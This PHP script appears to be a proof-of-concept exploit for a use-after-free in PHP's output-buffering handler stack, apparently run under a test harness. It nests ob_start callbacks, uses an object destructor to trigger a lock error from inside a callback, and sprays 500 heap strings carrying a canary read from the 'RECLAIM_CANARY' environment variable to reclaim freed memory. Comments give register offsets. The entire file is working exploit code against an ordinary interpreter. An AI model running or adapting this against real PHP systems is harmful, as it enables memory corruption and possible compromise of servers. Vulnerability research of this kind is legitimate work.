<?php
error_reporting(0);
register_shutdown_function(function() { exit(0); });

$canary_hex = getenv('RECLAIM_CANARY');
if ($canary_hex === false) exit(1);
$canary_int = unpack("q", hex2bin($canary_hex))[1];

class Trigger {
    private int $ci;
    public function __construct(int $ci) { $this->ci = $ci; }
    public function __destruct() {
        $ci = $this->ci;
        for ($i = 0; $i < 13; $i++) {
            ob_start();
        }
        $canary_bytes = pack("q", $ci);
        $pad = str_repeat("\x00", 80);
        $prefix = "\x00\x00\x00\x00\x00\x00\x00\x00";
        $spray = array_fill(0, 500, null);
        for ($i = 0; $i < 500; $i++) {
            $spray[$i] = $prefix . $canary_bytes . $pad;
        }
        $GLOBALS['_spray'] = $spray;
    }
}

// 3 simple handlers at indices 0-2
for ($i = 0; $i < 3; $i++) {
    ob_start(function($buf) { return $buf; });
}

// Trigger handler at index 3: x19 = P + 3*8 = P + 24
$trigger = new Trigger($canary_int);
ob_start(function($buf) use ($trigger) {
    return $buf;
});
unset($trigger);

// Lock-trigger at index 4: calling ob_start from callback triggers lock_error
ob_start(function($buf) {
    ob_start(function($b) { return $b; });
    return $buf;
}, 1);

echo "x";
